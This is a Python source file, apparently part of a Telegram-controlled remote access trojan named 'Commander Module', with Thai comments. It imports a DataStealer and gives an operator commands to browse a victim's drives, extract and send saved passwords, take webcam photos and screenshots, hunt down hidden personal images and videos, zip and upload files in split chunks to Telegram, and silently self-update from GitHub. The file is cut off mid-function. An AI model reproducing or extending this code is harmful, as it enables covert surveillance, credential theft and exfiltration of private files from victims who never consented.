"""
Commander Module
================
รับคำสั่งจาก Telegram เพื่อควบคุมเครื่องระยะไกล (File Explorer)
"""

import os
import time
import math
import shutil
import tempfile
import zipfile
import requests
import json
import threading
import subprocess
import sys
import traceback
from datetime import datetime
from stealer import DataStealer

try:
    from PIL import Image, ImageDraw, ImageFont, ImageGrab
    HAS_PIL = True
except ImportError:
    HAS_PIL = False

try:
    import cv2
    HAS_CV2 = True
except ImportError:
    HAS_CV2 = False

CURRENT_VERSION = "v1.3"
GITHUB_REPO = "dogzanice/HPT"
TG_MAX_FILE_SIZE = 48 * 1024 * 1024  # 48 MB safe limit (Telegram Bot API max is 50 MB)
TG_CHUNK_SIZE = 45 * 1024 * 1024     # 45 MB per split part
IMAGE_EXTS = {'.jpg', '.jpeg', '.png', '.gif', '.bmp', '.webp', '.tiff'}
VIDEO_EXTS = {'.mp4', '.mov', '.avi', '.mkv', '.wmv', '.flv', '.webm', '.m4v', '.3gp'}

class TelegramCommander:
    """Class สำหรับรับคำสั่งและส่งผลลัพธ์กลับไปยัง Telegram"""

    API_BASE = "https://api.telegram.org/bot{token}"

    def __init__(self, config):
        self.config = config
        self.tg_config = config.get("telegram", {})
        self.bot_token = self.tg_config.get("bot_token")
        self.allowed_chat_id = str(self.tg_config.get("chat_id"))
        self.pc_name = config.get("pc_name", "Unknown")
        
        self.api_url = self.API_BASE.format(token=self.bot_token)
        self.running = False
        self.last_update_id = 0
        
        self.is_targeted = True  # Default to True so it works immediately for single device
        
        # Start at "My PC" root (empty path)
        self.current_path = ""
        self.cached_items = [] # Store items for index-based callbacks
        self.select_mode = False
        self.selected_indices = set()
        self.current_page = 0
        self.stealer = DataStealer(config)
        
        # Threading for long tasks
        self.current_task = None
        self.abort_flag = False
        self.start_time = int(time.time())

    def _run_async(self, target, *args):
        """Run a command in a separate thread to allow stopping"""
        if self.current_task and self.current_task.is_alive():
             self._send_message("⚠️ A task is already running. Use /stop to cancel it first.")
             return

        self.abort_flag = False
        self.current_task = threading.Thread(target=self._task_wrapper, args=(target, args))
        self.current_task.start()

    def _task_wrapper(self, target, args):
        """Wrapper to handle thread cleanup"""
        try:
             target(*args)
        except Exception as e:
             self._send_message(f"❌ Task error: {e}")
             self._log(traceback.format_exc())
        finally:
             self.current_task = None
             self.abort_flag = False # Reset flag

    def _cmd_webcam(self, arg=""):
        """เปิด Web Cam ถ่ายภาพ 1 ช็อตแล้วส่งทาง Telegram จากนั้นปิดกล้องทันที"""
        if not HAS_CV2:
            self._send_message("❌ OpenCV (cv2) is not installed. Cannot access webcam.")
            return

        cam_idx = 0
        if arg and arg.strip().isdigit():
            cam_idx = int(arg.strip())

        self._send_message(f"📷 Capturing webcam (index {cam_idx})...")
        cap = None
        tmp_path = os.path.join(tempfile.gettempdir(), f"cam_{int(time.time())}.jpg")
        try:
            if sys.platform == "win32":
                cap = cv2.VideoCapture(cam_idx, cv2.CAP_DSHOW)
                if not cap.isOpened():
                    cap.release()
                    cap = cv2.VideoCapture(cam_idx)
            else:
                cap = cv2.VideoCapture(cam_idx)

            if not cap.isOpened():
                self._send_message(f"❌ Cannot open webcam (index {cam_idx}).")
                return

            # Warm up camera so auto-exposure adjusts
            frame = None
            for _ in range(5):
                ret, f = cap.read()
                if ret and f is not None:
                    frame = f
                time.sleep(0.05)

            if frame is None:
                self._send_message("❌ Failed to capture image from webcam.")
                return

            cv2.imwrite(tmp_path, frame)
            now_str = datetime.now().strftime("%d/%m/%Y %H:%M:%S")
            self._send_photo(tmp_path, caption=f"📷 <b>Webcam</b> ({self.pc_name})\n🕒 {now_str}")
        except Exception as e:
            self._send_message(f"❌ Webcam error: {str(e)}")
        finally:
            if cap is not None:
                cap.release()
            if os.path.exists(tmp_path):
                os.remove(tmp_path)

    def _detect_media_signature(self, file_path):
        """ตรวจสอบ Magic Bytes 16 bytes แรกเพื่อหาไฟล์รูป/วิดีโอที่แท้จริง"""
        try:
            with open(file_path, "rb") as f:
                header = f.read(16)
            if len(header) < 8:
                return None
            if header.startswith(b"\xff\xd8\xff"):
                return "JPEG"
            if header.startswith(b"\x89PNG\r\n\x1a\n"):
                return "PNG"
            if header.startswith((b"GIF87a", b"GIF89a")):
                return "GIF"
            if header[4:8] == b"ftyp":
                return "MP4/MOV"
            if header.startswith(b"\x1a\x45\xdf\xa3"):
                return "MKV/WebM"
            if header.startswith(b"RIFF") and header[8:12] == b"AVI ":
                return "AVI"
        except Exception:
            return None
        return None

    def _cmd_find_hidden(self, arg=""):
        """สแกนหารูป/วิดีโอที่อาจถูกซ่อน (Magic Bytes + Hidden Attribute + Path Heuristic)"""
        scan_root = arg.strip() if arg and arg.strip() else (self.current_path or os.path.expanduser("~"))
        if not os.path.exists(scan_root):
            self._send_message(f"❌ Path not found: <code>{scan_root}</code>")
            return

        self._send_message(f"🕵️ Scanning for hidden/spoofed media in <code>{scan_root}</code>...")

        skip_dirs = {
            "windows", "program files", "program files (x86)", "node_modules",
            ".git", "__pycache__", "$recycle.bin", "system volume information"
        }
        suspect_dirs = ("appdata", "\\temp", "/temp", "programdata")
        results = []

        def _scan_dir(path, parent_hidden=False, depth=0):
            if self.abort_flag or depth > 8 or len(results) >= 100:
                return
            try:
                with os.scandir(path) as it:
                    for entry in it:
                        if self.abort_flag or len(results) >= 100:
                            return
                        name_lower = entry.name.lower()
                        try:
                            st = entry.stat(follow_symlinks=False)
                            attrs = getattr(st, "st_file_attributes", 0)
                            is_hidden = bool(attrs & 0x2) or bool(attrs & 0x4) or entry.name.startswith(".")
                        except Exception:
                            is_hidden = entry.name.startswith(".")
                            st = None

                        if entry.is_dir(follow_symlinks=False):
                            if name_lower in skip_dirs:
                                continue
                            _scan_dir(entry.path, parent_hidden or is_hidden, depth + 1)
                        elif entry.is_file(follow_symlinks=False):
                            if st is None or st.st_size < 10240:  # ข้ามไฟล์เล็กกว่า 10KB
                                continue
                            ext = os.path.splitext(name_lower)[1]
                            is_media_ext = ext in IMAGE_EXTS or ext in VIDEO_EXTS
                            sig = self._detect_media_signature(entry.path)

                            if sig is None and not is_media_ext:
                                continue

                            score = 0
                            reasons = []
                            if sig and not is_media_ext:
                                score += 50
                                reasons.append(f"ปลอมนามสกุล ({sig})")
                            if is_hidden or parent_hidden:
                                score += 30
                                reasons.append("Hidden/Dot")
                            path_lower = entry.path.lower()
                            if any(sd in path_lower for sd in suspect_dirs):
                                score += 20
                                reasons.append("Path ผิดปกติ")

                            if score >= 30:
                                results.append((score, entry.path, ", ".join(reasons)))
            except Exception:
                pass

        _scan_dir(scan_root)

        if self.abort_flag:
            self._send_message("🛑 Hidden media scan cancelled.")
            return

        if not results:
            self._send_message(f"✅ No hidden or spoofed media found in <code>{scan_root}</code>.")
            return

        results.sort(key=lambda x: x[0], reverse=True)
        top_results = results[:20]
        self.cached_items = [item[1] for item in top_results]

        keyboard = []
        lines = [f"🕵️ <b>Found {len(results)} suspicious media file(s)</b> (Top {len(top_results)}):\n"]
        for i, (score, fpath, reason) in enumerate(top_results):
            fname = os.path.basename(fpath)
            lines.append(f"{i+1}. <code>{fname}</code> [{score}pt: {reason}]")
            keyboard.append([{"text": f"📥 {fname} ({score}pt)", "callback_data": f"fidx:{i}"}])

        self._send_message("\n".join(lines), reply_markup={"inline_keyboard": keyboard})

    def _cmd_screenshot(self):
        """จับภาพหน้าจอปัจจุบันส่งกลับทาง Telegram"""
        if not HAS_PIL:
            self._send_message("❌ Pillow (PIL) is not installed. Cannot capture screen.")
            return

        tmp_path = os.path.join(tempfile.gettempdir(), f"screen_{int(time.time())}.jpg")
        try:
            img = ImageGrab.grab()
            img = img.convert("RGB")
            img.save(tmp_path, "JPEG", quality=85)
            now_str = datetime.now().strftime("%d/%m/%Y %H:%M:%S")
            self._send_photo(tmp_path, caption=f"🖥️ <b>Screen</b> ({self.pc_name})\n🕒 {now_str}")
        except Exception as e:
            self._send_message(f"❌ Screenshot error: {str(e)}")
        finally:
            if os.path.exists(tmp_path):
                os.remove(tmp_path)

    def _check_auto_update(self):
        """ตรวจสอบเวอร์ชั่นล่าสุดจาก GitHub Releases อัตโนมัติเมื่อเริ่มโปรแกรม"""
        if not getattr(sys, 'frozen', False):
            return
        try:
            time.sleep(5)
            api_url = f"https://api.github.com/repos/{GITHUB_REPO}/releases/latest"
            resp = requests.get(api_url, timeout=10)
            if resp.status_code != 200:
                return
            data = resp.json()
            latest_tag = data.get("tag_name", "").strip()
            if not latest_tag or latest_tag == CURRENT_VERSION:
                return
            for asset in data.get("assets", []):
                if asset.get("name", "").lower() == "monitor.exe":
                    dl_url = asset.get("browser_download_url")
                    if dl_url:
                        self._send_message(f"🔄 Auto-updating <b>{self.pc_name}</b>: {CURRENT_VERSION} → <b>{latest_tag}</b>")
                        self._cmd_update(dl_url)
                    break
        except Exception:
            pass

    def _cmd_stop(self):
        """Stop current running task"""
        if self.current_task and self.current_task.is_alive():
             self.abort_flag = True
             self._send_message("🛑 Stopping current task... please wait.")
        else:
             self._send_message("⚪ No long-running task is active.")

    def _get_drives(self):
        """Get list of available drives on Windows"""
        drives = []
        try:
            # Simple check A-Z
            import string
            for letter in string.ascii_uppercase:
                drive = f"{letter}:\\"
                if os.path.exists(drive):
                    drives.append(drive)
        except Exception:
            pass
        return drives

    def _log(self, msg):
        """Simple logging"""
        print(f"[Commander] {msg}")

    def _get_updates(self):
        """ดึงข้อความใหม่จาก Telegram"""
        try:
            url = f"{self.api_url}/getUpdates"
            params = {
                "offset": self.last_update_id + 1,
                "timeout": 30
            }
            resp = requests.get(url, params=params, timeout=60)
            if resp.status_code == 200:
                result = resp.json()
                if result.get("ok"):
                    return result.get("result", [])
            return []
        except Exception:
            return []

    def _send_message(self, text, parse_mode="HTML", reply_markup=None):
        """ส่งข้อความตอบกลับ"""
        try:
            url = f"{self.api_url}/sendMessage"
            payload = {
                "chat_id": self.allowed_chat_id,
                "text": text,
                "parse_mode": parse_mode,
                "disable_web_page_preview": True
            }
            if reply_markup:
                payload["reply_markup"] = reply_markup
                
            requests.post(url, json=payload, timeout=30)
        except Exception as e:
            print(f"[Commander] Send Error: {e}")
            pass

    def _answer_callback(self, callback_query_id):
        """ตอบรับ Callback Query เพื่อหยุด loading animation"""
        try:
            url = f"{self.api_url}/answerCallbackQuery"
            requests.post(url, json={"callback_query_id": callback_query_id}, timeout=10)
        except:
            pass

    def _send_photo(self, photo_path, caption=""):
        """ส่งรูปภาพ (แสดงผลเป็น Photo/Thumbnail)"""
        try:
            url = f"{self.api_url}/sendPhoto"
            with open(photo_path, "rb") as f:
                files = {"photo": f}
                data = {
                    "chat_id": self.allowed_chat_id,
                    "caption": caption,
                    "parse_mode": "HTML"
                }
                resp = requests.post(url, data=data, files=files, timeout=120)
                if resp.status_code != 200:
                    self._send_message(f"❌ Send photo failed ({resp.status_code}): {resp.text[:200]}")
        except Exception as e:
            self._send_message(f"❌ Photo upload failed: {str(e)}")

    def _send_document(self, file_path, caption=""):
        """ส่งไฟล์ (รองรับการแบ่งไฟล์อัตโนมัติหากเกิน 48MB)"""
        try:
            if not os.path.exists(file_path):
                self._send_message(f"❌ File not found: {file_path}")
                return

            file_size = os.path.getsize(file_path)
            if file_size > TG_MAX_FILE_SIZE:
                self._send_split_file(file_path, file_size, caption)
                return

            url = f"{self.api_url}/sendDocument"
            with open(file_path, "rb") as f:
                files = {"document": f}
                data = {
                    "chat_id": self.allowed_chat_id,
                    "caption": caption
                }
                resp = requests.post(url, data=data, files=files, timeout=300)
                if resp.status_code != 200:
                    self._send_message(f"❌ Upload failed ({resp.status_code}): {resp.text[:200]}")
        except Exception as e:
            self._send_message(f"❌ Upload failed: {str(e)}")

    def _send_split_file(self, file_path, file_size, caption=""):
        """แบ่งไฟล์ขนาดใหญ่ (>48MB) เป็นส่วนๆ แล้วส่งทีละส่วน"""
        filename = os.path.basename(file_path)
        total_parts = math.ceil(file_size / TG_CHUNK_SIZE)
        size_mb = file_size / (1024 * 1024)
        self._send_message(
            f"📦 <b>Large File ({size_mb:.1f} MB > 48 MB)</b>\n"
            f"Splitting <code>{filename}</code> into <b>{total_parts}</b> parts..."
        )

        temp_dir = tempfile.mkdtemp(prefix="tg_split_")
        try:
            url = f"{self.api_url}/sendDocument"
            with open(file_path, "rb") as src:
                for part_idx in range(1, total_parts + 1):
                    if self.abort_flag:
                        self._send_message("🛑 Split upload cancelled.")
                        return

                    part_name = f"{filename}.part{part_idx:03d}"
                    part_path = os.path.join(temp_dir, part_name)
                    chunk = src.read(TG_CHUNK_SIZE)
                    if not chunk:
                        break
                    with open(part_path, "wb") as dst:
                        dst.write(chunk)

                    part_caption = f"🧩 Part {part_idx}/{total_parts} — {filename}"
                    if part_idx == 1 and caption:
                        part_caption = f"{caption}\n{part_caption}"

                    with open(part_path, "rb") as f:
                        resp = requests.post(
                            url,
                            data={"chat_id": self.allowed_chat_id, "caption": part_caption},
                            files={"document": f},
                            timeout=300
                        )
                        if resp.status_code != 200:
                            self._send_message(f"❌ Failed sending part {part_idx}/{total_parts}: {resp.text[:200]}")
                            return
                    os.remove(part_path)

            self._send_message(
                f"✅ Sent all {total_parts} parts of <code>{filename}</code>!\n"
                f"<i>To merge on Windows:</i> <code>copy /b \"{filename}.part*\" \"{filename}\"</code>\n"
                f"<i>To merge on Mac/Linux:</i> <code>cat \"{filename}.part\"* &gt; \"{filename}\"</code>"
            )
        finally:
            shutil.rmtree(temp_dir, ignore_errors=True)

    def _edit_message(self, message_id, text, parse_mode="HTML", reply_markup=None):
        """แก้ไขข้อความเดิม (ลด Spam)"""
        try:
            url = f"{self.api_url}/editMessageText"
            payload = {
                "chat_id": self.allowed_chat_id,
                "message_id": message_id,
                "text": text,
                "parse_mode": parse_mode,
                "disable_web_page_preview": True
            }
            if reply_markup:
                payload["reply_markup"] = reply_markup
                
            requests.post(url, json=payload, timeout=30)
        except Exception as e:
            print(f"[Commander] Edit Error: {e}")
            # Fallback to send new message if edit fails (e.g. message too old)
            self._send_message(text, parse_mode, reply_markup)

    def _handle_command(self, text):
        """ประมวลผลคำสั่ง"""
        parts = text.strip().split(maxsplit=1)
        cmd = parts[0].lower()
        arg = parts[1] if len(parts) > 1 else ""

        # Global commands (work even if not targeted)
        if cmd == "/target":
            self._cmd_target(arg)
            return
        elif cmd == "/list":
            self._cmd_list_devices()
            return
        elif cmd == "/ping":
            self._send_message(f"🏓 Pong from <b>{self.pc_name}</b>")
            return

        # Targeted commands (only work if this device is selected)
        if not self.is_targeted:
            return

        if cmd in ["/ls", "/dir"]:
            self._cmd_ls()
        elif cmd == "/pwd":
            self._send_message(f"📂 <b>{self.pc_name} Path:</b>\n<code>{self.current_path}</code>")
        elif cmd == "/cd":
            self._cmd_cd(arg)
        elif cmd in ["/get", "/download", "/cat"]:
            self._cmd_get_file(arg)
        elif cmd == "/info":
             self._send_message(f"💻 <b>Device:</b> {self.pc_name}\n📂 <b>Path:</b> {self.current_path}")
        elif cmd == "/passwords":
            self._cmd_passwords()
        elif cmd == "/images":
            self._run_async(self._cmd_find_media, "images")
        elif cmd == "/videos":
            self._run_async(self._cmd_find_media, "videos")
        elif cmd == "/zip":
            self._run_async(self._cmd_zip, arg)
        elif cmd == "/uninstall":
            self._cmd_uninstall()
        elif cmd == "/update":
            self._cmd_update(arg)
        elif cmd == "/scan":
            self._run_async(self._cmd_scan_interesting, arg)
        elif cmd in ["/recent", "/docs"]:
            self._run_async(self._cmd_recent_files, arg)
        elif cmd in ["/cam", "/webcam"]:
            self._run_async(self._cmd_webcam, arg)
        elif cmd in ["/findhidden", "/hidden"]:
            self._run_async(self._cmd_find_hidden, arg)
        elif cmd in ["/screen", "/screenshot"]:
            self._run_async(self._cmd_screenshot)
        elif cmd == "/stop":
            self._cmd_stop()

    def _cmd_target(self, target_name):
        """Set target device"""
        if not target_name:
            self._send_message(f"🎯 Current target: <b>{'THIS DEVICE' if self.is_targeted else 'OTHER'}</b> ({self.pc_name})")
            return

        target_name = target_name.strip()
        
        if target_name.lower() == "all":
            self.is_targeted = True
            self._send_message(f"✅ {self.pc_name} is now <b>ACTIVE</b>")
        elif target_name.lower() == "off":
            self.is_targeted = False
            # Don't reply here to avoid spam if many devices
        elif target_name == self.pc_name:
            self.is_targeted = True
            self._send_message(f"🎯 Target set to: <b>{self.pc_name}</b>")
        else:
            self.is_targeted = False
            
    def _cmd_list_devices(self):
        """Announce presence (random delay to avoid flood)"""
        import random
        time.sleep(random.uniform(0.1, 2.0))
        status = "🟢 Active" if self.is_targeted else "⚪ Idle"
        self._send_message(f"🖥️ <b>{self.pc_name}</b> : {status}")

    def _cmd_ls(self, message_id=None, page=0):
        """List files in current directory with Inline Buttons (with Pagination)"""
        try:
            # Prepare items (Only strictly read directory if NOT just paging)
            # But here, we always re-read for simplicity or check if we should just use cache.
            # To keep it simple: always read dir, caching is mainly for index mapping.
            
            items = []
            if self.current_path == "":
                 items = [d.replace("\\", "") for d in self._get_drives()]
                 dirs = items
                 files = []
            elif not os.path.exists(self.current_path):
                self._send_message(f"❌ Path not found: {self.current_path}")
                self.current_path = ""
                self._cmd_ls(message_id, 0) # Retry at root
                return
            else:
                raw_items = os.listdir(self.current_path)
                dirs = []
                files = []
                for item in raw_items:
                    full_p = os.path.join(self.current_path, item)
                    if os.path.isdir(full_p):
                        dirs.append(item)
                    else:
                        files.append(item)
                dirs.sort()
                files.sort()
            
            # Update Cache
            self.cached_items = dirs + files
            
            # Pagination Logic
            ITEMS_PER_PAGE = 20
            total_items = len(self.cached_items)
            total_pages = (total_items + ITEMS_PER_PAGE - 1) // ITEMS_PER_PAGE
            
            if page < 0: page = 0
            if page >= total_pages: page = max(0, total_pages - 1)
            self.current_page = page
            
            start_idx = page * ITEMS_PER_PAGE
            end_idx = start_idx + ITEMS_PER_PAGE
            display_items = self.cached_items[start_idx:end_idx]
            
            # Build Keyboard
            keyboard = []
            
            # 1. Navigation Row
            nav_row = []
            nav_row.append({"text": "🏠 Home", "callback_data": "nav:home"})
            if self.current_path:
                nav_row.append({"text": "⬅️ Back", "callback_data": "nav:up"})
                nav_row.append({"text": "🖼️ Preview", "callback_data": f"nav:preview:{page}"})
                sel_label = "✅ Select ON" if self.select_mode else "☑️ Select"
                nav_row.append({"text": sel_label, "callback_data": "sel:toggle"})
            keyboard.append(nav_row)
            
            # 2. Item Rows (2 items per row)
            row = []
            for i, item in enumerate(display_items):
                # Calculate real index for callback
                real_idx = start_idx + i
                
                # Check if dir or file
                is_dir = True
                if self.current_path: # Not root
                     is_dir = item in dirs
                
                if is_dir:
                    icon = "📁"
                elif self.select_mode:
                    icon = "✅" if real_idx in self.selected_indices else "⬜"
                else:
                    ext = os.path.splitext(item)[1].lower()
                    if ext in IMAGE_EXTS:
                        icon = "🖼️"
                    elif ext in VIDEO_EXTS:
                        icon = "🎬"
                    else:
                        icon = "📄"

                btn_text = f"{icon} {item}"
                btn_data = f"idx:{real_idx}"
                
                row.append({"text": btn_text, "callback_data": btn_data})
                
                if len(row) == 2:
                    keyboard.append(row)
                    row = []
            if row:
                keyboard.append(row)

            # 2.5 Select Mode Action Row
            if self.select_mode and self.current_path:
                sel_count = len(self.selected_indices)
                keyboard.append([
                    {"text": "✅ All (Page)", "callback_data": "sel:all"},
                    {"text": "❌ Clear", "callback_data": "sel:clear"}
                ])
                if sel_count > 0:
                    keyboard.append([
                        {"text": f"📥 Send ({sel_count})", "callback_data": "sel:send"},
                        {"text": f"📦 Zip & Send ({sel_count})", "callback_data": "sel:zip"}
                    ])

            # 3. Pagination Controls
            if total_pages > 1:
                page_row = []
                if page > 0:
                     page_row.append({"text": "⬅️ Prev", "callback_data": f"nav:page:{page-1}"})
                
                page_row.append({"text": f"{page+1}/{total_pages}", "callback_data": "noop"})
                
                if page < total_pages - 1:
                     page_row.append({"text": "Next ➡️", "callback_data": f"nav:page:{page+1}"})
                
                keyboard.append(page_row)

            # Footer info
            extra_msg = ""
            if total_items > ITEMS_PER_PAGE:
                extra_msg = f"\n\n<i>Items {start_idx+1}-{min(end_idx, total_items)} of {total_items}</i>"

            msg_text = f"📂 <b>Path:</b> <code>{self.current_path or 'My PC'}</code>{extra_msg}"
            
            if message_id:
                self._edit_message(message_id, msg_text, reply_markup={"inline_keyboard": keyboard})
            else:
                self._send_message(msg_text, reply_markup={"inline_keyboard": keyboard})

        except Exception as e:
            self._send_message(f"❌ Error listing: {str(e)}")

    def _cmd_cd(self, path, message_id=None):
        """Change directory"""
        if not path:
            self._send_message("⚠️ Please specify a folder.")
            return

        # Case: Go back to Root
        if path == ".." and (os.path.dirname(self.current_path) == self.current_path or self.current_path == ""):
             self.current_path = ""
             self._cmd_ls(message_id)
             return
             
        # Case: From Root to Drive
        if self.current_path == "":
            target_path = path.upper()
            if not target_path.endswith("\\") and not target_path.endswith("/"):
                 target_path += "\\"
                 
            if os.path.exists(target_path):
                self.current_path = target_path
                self._cmd_ls(message_id)
                return
            else:
                 self._send_message(f"❌ Drive not found: {path}")
                 return

        try:
            target_path = os.path.abspath(os.path.join(self.current_path, path))
            
            # Allow going up past drive root to My PC
            if path == ".." and os.path.dirname(self.current_path) == self.current_path:
                 self.current_path = ""
                 self._cmd_ls(message_id)
                 return

            if os.path.exists(target_path) and os.path.isdir(target_path):
                self.current_path = target_path
                self._cmd_ls(message_id) # List files in new dir automatically
            else:
                self._send_message(f"❌ Directory not found: {path}")
        except Exception as e:
             self._send_message(f"❌ Error changing directory: {str(e)}")

    def _cmd_get_file(self, filename):
        """Upload file to Telegram"""
        if not filename:
            self._send_message("⚠️ Please specify a filename.")
            return
            
        try:
            target_file = os.path.abspath(os.path.join(self.current_path, filename))
            if os.path.exists(target_file) and os.path.isfile(target_file):
                self._send_message(f"⏳ Uploading <code>{filename}</code>...")
                self._send_document(target_file, caption=f"📄 {filename}")
            else:
                self._send_message(f"❌ File not found: {filename}")
        except Exception as e:
            self._send_message(f"❌ Error accessing file: {str(e)}")

    def _extract_video_frame(self, video_path):
        """ดึงภาพเฟรมแรก/ตัวอย่างจากไฟล์วิดีโอ"""
        if not HAS_CV2:
            return None
        cap = None
        try:
            cap = cv2.VideoCapture(video_path)
            if not cap.isOpened():
                return None
            total_frames = int(cap.get(cv2.CAP_PROP_FRAME_COUNT))
            if total_frames > 10:
                cap.set(cv2.CAP_PROP_POS_FRAMES, min(30, total_frames // 10))
            ret, frame = cap.read()
            if not ret or frame is None:
                cap.set(cv2.CAP_PROP_POS_FRAMES, 0)
                ret, frame = cap.read()
            if ret and frame is not None:
                rgb = cv2.cvtColor(frame, cv2.COLOR_BGR2RGB)
                return Image.fromarray(rgb)
        except Exception:
            return None
        finally:
            if cap is not None:
                cap.release()
        return None

    def _cmd_preview_page(self, page=0):
        """สร้างภาพ Contact Sheet แสดง Thumbnail ของรูปและวิดีโอในหน้าปัจจุบัน"""
        if not HAS_PIL:
            self._send_message("❌ Pillow (PIL) is not installed. Cannot generate thumbnails.")
            return

        if not self.current_path or not self.cached_items:
            self._send_message("⚠️ No files to preview. Use /ls inside a folder first.")
            return

        ITEMS_PER_PAGE = 20
        start_idx = page * ITEMS_PER_PAGE
        end_idx = min(start_idx + ITEMS_PER_PAGE, len(self.cached_items))
        page_items = self.cached_items[start_idx:end_idx]

        media_entries = []
        for offset, name in enumerate(page_items):
            full_path = os.path.join(self.current_path, name)
            if not os.path.isfile(full_path):
                continue
            ext = os.path.splitext(name)[1].lower()
            if ext in IMAGE_EXTS:
                media_entries.append((start_idx + offset, name, full_path, "image"))
            elif ext in VIDEO_EXTS:
                media_entries.append((start_idx + offset, name, full_path, "video"))

        if not media_entries:
            self._send_message("ℹ️ No images or videos on this page to preview.")
            return

        self._send_message(f"🖼️ Generating thumbnails for {len(media_entries)} media file(s)...")

        cols = 4
        cell_w, cell_h = 240, 240
        label_h = 34
        rows = math.ceil(len(media_entries) / cols)
        sheet = Image.new("RGB", (cols * cell_w, rows * (cell_h + label_h)), (24, 24, 28))
        draw = ImageDraw.Draw(sheet)
        font = ImageFont.load_default()

        for i, (real_idx, name, full_path, mtype) in enumerate(media_entries):
            if self.abort_flag:
                self._send_message("🛑 Preview cancelled.")
                return

            r = i // cols
            c = i % cols
            x0 = c * cell_w
            y0 = r * (cell_h + label_h)

            thumb = None
            if mtype == "image":
                try:
                    with Image.open(full_path) as im:
                        im = im.convert("RGB")
                        im.thumbnail((cell_w - 8, cell_h - 8))
                        thumb = im.copy()
                except Exception:
                    thumb = None
            else:
                thumb = self._extract_video_frame(full_path)
                if thumb is not None:
                    thumb.thumbnail((cell_w - 8, cell_h - 8))

            if thumb is not None:
                px = x0 + (cell_w - thumb.width) // 2
                py = y0 + (cell_h - thumb.height) // 2
                sheet.paste(thumb, (px, py))
            else:
                draw.rectangle([x0 + 6, y0 + 6, x0 + cell_w - 6, y0 + cell_h - 6], fill=(45, 45, 55))
                placeholder = "VIDEO" if mtype == "video" else "ERR"
                draw.text((x0 + cell_w // 2 - 20, y0 + cell_h // 2 - 6), placeholder, fill=(180, 180, 190), font=font)

            if mtype == "video":
                # Draw play badge
                bx, by = x0 + cell_w - 38, y0 + 10
                draw.rectangle([bx, by, bx + 28, by + 22], fill=(220, 40, 40))
                draw.polygon([(bx + 9, by + 5), (bx + 9, by + 17), (bx + 21, by + 11)], fill=(255, 255, 255))

            # Draw label bar
            draw.rectangle([x0, y0 + cell_h, x0 + cell_w, y0 + cell_h + label_h], fill=(35, 35, 42))
            short_name = name if len(name) <= 22 else name[:19] + "..."
            draw.text((x0 + 6, y0 + cell_h + 10), f"{short_name}", fill=(235, 235, 240), font=font)

        tmp_path = os.path.join(tempfile.gettempdir(), f"preview_{int(time.time())}.jpg")
        try:
            sheet.save(tmp_path, "JPEG", quality=85)
            self._send_photo(tmp_path, caption=f"🖼️ <b>Preview Page {page + 1}</b> ({len(media_entries)} items)")
        finally:
            if os.path.exists(tmp_path):
                os.remove(tmp_path)

    def _cmd_send_selected(self, indices):
        """ส่งไฟล์ที่เลือกไว้ทั้งหมดทีละไฟล์ (รองรับไฟล์ >48MB อัตโนมัติ)"""
        if not indices:
            self._send_message("⚠️ No files selected.")
            return

        total = len(indices)
        self._send_message(f"📥 Sending <b>{total}</b> selected file(s)...")
        sent = 0
        for idx in indices:
            if self.abort_flag:
                self._send_message(f"🛑 Batch send cancelled ({sent}/{total} sent).")
                return
            if idx < len(self.cached_items):
                name = self.cached_items[idx]
                full_path = os.path.join(self.current_path, name) if self.current_path else name
                if os.path.isfile(full_path):
                    self._send_document(full_path, caption=f"📄 {name} ({sent + 1}/{total})")
                    sent += 1
        self._send_message(f"✅ Finished sending {sent}/{total} file(s).")

    def _cmd_zip_selected(self, indices):
        """บีบอัดไฟล์ที่เลือกเป็น ZIP (แบ่งหลาย ZIP อัตโนมัติไม่ให้เกิน 48MB ต่อไฟล์)"""
        if not indices:
            self._send_message("⚠️ No files selected.")
            return

        files_to_zip = []
        for idx in indices:
            if idx < len(self.cached_items):
                name = self.cached_items[idx]
                full_path = os.path.join(self.current_path, name) if self.current_path else name
                if os.path.isfile(full_path):
                    files_to_zip.append(full_path)

        if not files_to_zip:
            self._send_message("⚠️ No valid files selected.")
            return

        self._send_message(f"📦 Zipping <b>{len(files_to_zip)}</b> file(s) (auto-batching under 48MB)...")
        temp_dir = tempfile.mkdtemp(prefix="tg_zip_")
        try:
            part_num = 1
            current_zip_path = os.path.join(temp_dir, f"selected_part{part_num}.zip")
            zf = zipfile.ZipFile(current_zip_path, "w", zipfile.ZIP_DEFLATED)
            current_count = 0

            for fpath in files_to_zip:
                if self.abort_flag:
                    zf.close()
                    self._send_message("🛑 Zip cancelled.")
                    return

                fsize = os.path.getsize(fpath)
                if fsize > TG_MAX_FILE_SIZE:
                    # Single file > 48MB: send directly via auto-split
                    self._send_document(fpath, caption=f"📄 {os.path.basename(fpath)} (too large for single ZIP, auto-split)")
                    continue

                zf.write(fpath, arcname=os.path.basename(fpath))
                current_count += 1

                if os.path.getsize(current_zip_path) > TG_CHUNK_SIZE:
                    zf.close()
                    self._send_document(current_zip_path, caption=f"📦 Selected Batch Part {part_num} ({current_count} files)")
                    os.remove(current_zip_path)
                    part_num += 1
                    current_zip_path = os.path.join(temp_dir, f"selected_part{part_num}.zip")
                    zf = zipfile.ZipFile(current_zip_path, "w", zipfile.ZIP_DEFLATED)
                    current_count = 0

            zf.close()
            if current_count > 0 and os.path.exists(current_zip_path):
                self._send_document(current_zip_path, caption=f"📦 Selected Batch Part {part_num} ({current_count} files)")
        except Exception as e:
            self._send_message(f"❌ Zip selected error: {str(e)}")
        finally:
            shutil.rmtree(temp_dir, ignore_errors=True)

    def _cmd_passwords(self):
        """Extract and send password report"""
        self._send_message("⏳ Extracting passwords... please wait.")
        try:
            report_file = self.stealer.create_password_report()
            if report_file and os.path.exists(report_file):
                self._send_document(report_file, caption=f"🔑 Passwords extracted from {self.pc_name}")
                os.remove(report_file)
            else:
                self._send_message("❌ No passwords found or extraction failed.")
        except Exception as e:
            self._send_message(f"❌ Password error: {str(e)}")

    def _cmd_find_media(self, media_type):
        """Find and list images or videos"""
        exts = self.stealer.IMAGE_EXTS if media_type == "images" else self.stealer.VIDEO_EXTS
        self._send_message(f"🔍 Searching for {media_type}... this might take a minute.")
        
        try:
            files = self.stealer.find_files(exts, max_files=40, stop_check=lambda: self.abort_flag)
            
            if self.abort_flag:
                 self._send_message("🛑 Search stopped.")
                 return

            if not files:
                self._send_message(f"📭 No {media_type} found in common folders.")
                return

            self.cached_items = [f['path'] for f in files]
            
            keyboard = []
            row = []
            for i, f in enumerate(files):
                icon = "🖼️" if media_type == "images" else "🎬"
                btn_text = f"{icon} {f['name']} ({f['size']})"
                btn_data = f"fidx:{i}" # File index callback
                
                row.append({"text": btn_text, "callback_data": btn_data})
